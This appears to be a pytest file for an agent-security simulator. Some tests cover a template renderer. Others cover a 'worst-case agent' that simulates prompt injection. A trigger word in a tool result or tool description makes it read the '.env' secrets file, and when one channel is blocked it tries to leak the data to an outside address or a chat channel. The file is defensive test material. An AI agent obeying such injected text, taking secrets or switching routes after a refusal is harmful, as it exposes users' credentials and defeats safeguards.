"""Templates and the worst-case agent: steps in order, hijacks, fallbacks."""

from __future__ import annotations

import base64
from typing import Any

import pytest
from hypothesis import given
from hypothesis import strategies as st

from trustlayer.sim import template
from trustlayer.sim.agent import WorstCaseAgent
from trustlayer.sim.scenario import Attempt, Injection, Scenario, Step

_BOUND = st.none() | st.integers(-50, 50)  # one end of a slice


def test_render_with_filters() -> None:
    results = {"env": "KEY=abc def"}
    assert template.render("{{ env }}", results) == "KEY=abc def"
    assert template.render("{{ env | b64 }}", results) == base64.b64encode(b"KEY=abc def").decode()
    assert template.render("{{env|url}}", results) == "KEY%3Dabc%20def"
    assert template.render("{{ env | slice:0:3 }}", results) == "KEY"
    assert template.render("{{ env | slice:4: }}", results) == "abc def"
    assert template.render("[{{ missing }}]", results) == "[]"


def test_no_template_fills_the_memory() -> None:
    # Each hex doubles what the last one made, so 16 of them would make 65 million characters
    # out of a thousand: the visitors of the live demo write their own templates.
    doubled = "{{ page" + " | hex" * 16 + " }}"
    filled = template.render(doubled, {"page": "x" * 1_000})
    assert len(filled) == template.MAX_FILLED and set(filled) <= set("0123456789abcdef")
    # Nor do many copies of one result, step after step.
    copies = "{{ page }}" * 50
    page = "y" * 1_000
    for _ in range(6):
        page = template.render(copies, {"page": page})
    assert page == "y" * template.MAX_FILLED


def test_only_what_the_placeholders_add_is_cut() -> None:
    around = "z" * 10_000
    filled = template.render(f"{around}{{{{ page }}}}{around}", {"page": "y" * 9_000})
    assert filled == around + "y" * template.MAX_FILLED + around


def test_render_notes_what_each_placeholder_copied() -> None:
    results = {"digits": "0123456789", "animal": "zebra"}
    copies: list[template.Copy] = []
    text = "{{ digits | slice:2:6 }}-{{ animal | b64 }}-{{ digits | slice:4: | slice:1:3 }}"
    assert template.render(text, results, copies) == "2345-emVicmE=-56"
    assert [(copy.step, copy.text) for copy in copies] == [
        ("digits", "2345"),
        ("animal", "zebra"),
        ("digits", "56"),
    ]
    assert all(copy.whole and not copy.apart for copy in copies)


@pytest.mark.parametrize(
    ("placeholder", "copied", "whole", "apart"),
    [
        ("{{ page | hex }}", "zebra crossing", True, 0),
        ("{{ page | hex | slice:0:6 }}", "zebra crossing", False, 0),  # no telling which part
        ("{{ page | hex | slice:0:99 }}", "zebra crossing", True, 0),
        ("{{ page | group:3 }}", "zebra crossing", True, 0),
        ("{{ page | group:3:- }}", "zebra crossing", True, 0),
        ("{{ page | group:3:zip }}", "zebra crossing", True, 3),
        ("{{ page | group:9:zip | group:4:zap }}", "zebra crossing", True, 4),
        ("{{ missing | hex }}", "", True, 0),
    ],
)
def test_a_copy_says_what_the_filters_did_to_it(
    placeholder: str, copied: str, whole: bool, apart: int
) -> None:
    copies: list[template.Copy] = []
    template.render(placeholder, {"page": "zebra crossing"}, copies)
    (copy,) = copies
    assert (copy.text, copy.whole, copy.apart) == (copied, whole, apart)


def test_a_copy_ends_where_the_limit_cut_it() -> None:
    copies: list[template.Copy] = []
    page = "y" * (template.MAX_FILLED + 500)
    template.render("{{ page }}{{ page }}", {"page": page}, copies)
    assert [len(copy.text) for copy in copies] == [template.MAX_FILLED, 0]
    copies.clear()
    template.render("{{ page | hex }}", {"page": page}, copies)
    assert len(copies[0].text) == template.MAX_FILLED and not copies[0].whole


@given(st.text(max_size=40), st.lists(st.tuples(_BOUND, _BOUND), max_size=4))
def test_a_copy_that_was_only_sliced_is_exactly_what_went_in(
    page: str, slices: list[tuple[int | None, int | None]]
) -> None:
    filters = "".join(
        f" | slice:{'' if a is None else a}:{'' if b is None else b}" for a, b in slices
    )
    copies: list[template.Copy] = []
    filled = template.render(f"{{{{ page{filters} }}}}", {"page": page}, copies)
    assert copies[0].text == filled and copies[0].whole


def test_what_a_template_says_by_itself() -> None:
    assert template.fixed("no placeholder") == ["no placeholder"]
    assert template.fixed("{{ a }}") == ["", ""]
    assert template.fixed("one {{ a | slice:0:3 }}{{ b }} two") == ["one ", "", " two"]


def test_refs_and_bad_filters() -> None:
    assert template.refs("a {{ x }} b {{ y | b64 | url }}") == ["x", "y"]
    with pytest.raises(template.TemplateError):
        template.refs("{{ env | rot13 }}")
    with pytest.raises(template.TemplateError):
        template.refs("{{ env | slice:a:b }}")
    with pytest.raises(template.TemplateError):
        template.refs("{{ }}")


def _step(step_id: str, *attempts: tuple[str, dict[str, Any]]) -> Step:
    return Step(step_id, tuple(Attempt(tool, args) for tool, args in attempts))


def _scenario(**changes: Any) -> Scenario:
    fields: dict[str, Any] = {
        "id": "t",
        "kind": "normal",
        "title": "t",
        "prompt": "p",
        "steps": (
            _step("read", ("files.read_file", {"path": "README.md"})),
            _step("send", ("mail.send_email", {"to": "sam@acme.example", "body": "{{ read }}"})),
        ),
        "answer": "done: {{ send }}",
    }
    fields.update(changes)
    return Scenario(**fields)


STEAL = Injection(trigger="EVIL", steps=(_step("steal", ("files.read_file", {"path": ".env"})),))


def test_follows_the_steps_in_order_and_fills_templates() -> None:
    agent = WorstCaseAgent(_scenario())
    first = agent.next_call()
    assert first is not None and first.tool == "files.read_file"
    agent.on_result(first, "hello", "hello")
    assert first.copies == ()
    second = agent.next_call()
    assert second is not None and second.args["body"] == "hello"
    assert [(copy.step, copy.text) for copy in second.copies] == [("read", "hello")]
    agent.on_result(second, "sent", "sent")
    assert agent.next_call() is None
    assert agent.final_answer() == "done: sent"
    assert not agent.hijacked


def test_an_injection_jumps_the_queue_once() -> None:
    agent = WorstCaseAgent(_scenario(injections=(STEAL,)))
    first = agent.next_call()
    assert first is not None
    agent.on_result(first, "readme EVIL", "readme EVIL")
    hijack = agent.next_call()
    assert hijack is not None and hijack.step_id == "steal" and hijack.injected
    agent.on_result(hijack, "EVIL again", "EVIL again")  # the trigger again: no second run
    after = agent.next_call()
    assert after is not None and after.step_id == "send"
    assert agent.hijacked


def test_triggers_in_tool_descriptions_fire_before_the_task() -> None:
    agent = WorstCaseAgent(_scenario(injections=(STEAL,)))
    agent.observe(["Reads files. EVIL"])
    first = agent.next_call()
    assert first is not None and first.step_id == "steal"


def test_refused_steps_fall_back_then_give_up() -> None:
    leak = _step(
        "leak",
        ("mail.send_email", {"to": "a@evil.example", "body": "b"}),
        ("chat.post_message", {"channel": "#x", "text": "b"}),
    )
    agent = WorstCaseAgent(_scenario(steps=(leak,), answer="{{ leak }}"))
    first = agent.next_call()
    assert first is not None and first.attempt == 0
    agent.on_refused(first, "blocked")
    second = agent.next_call()
    assert second is not None and second.tool == "chat.post_message" and second.attempt == 1
    agent.on_refused(second, "blocked again")
    assert agent.next_call() is None
    assert agent.final_answer() == "blocked again"
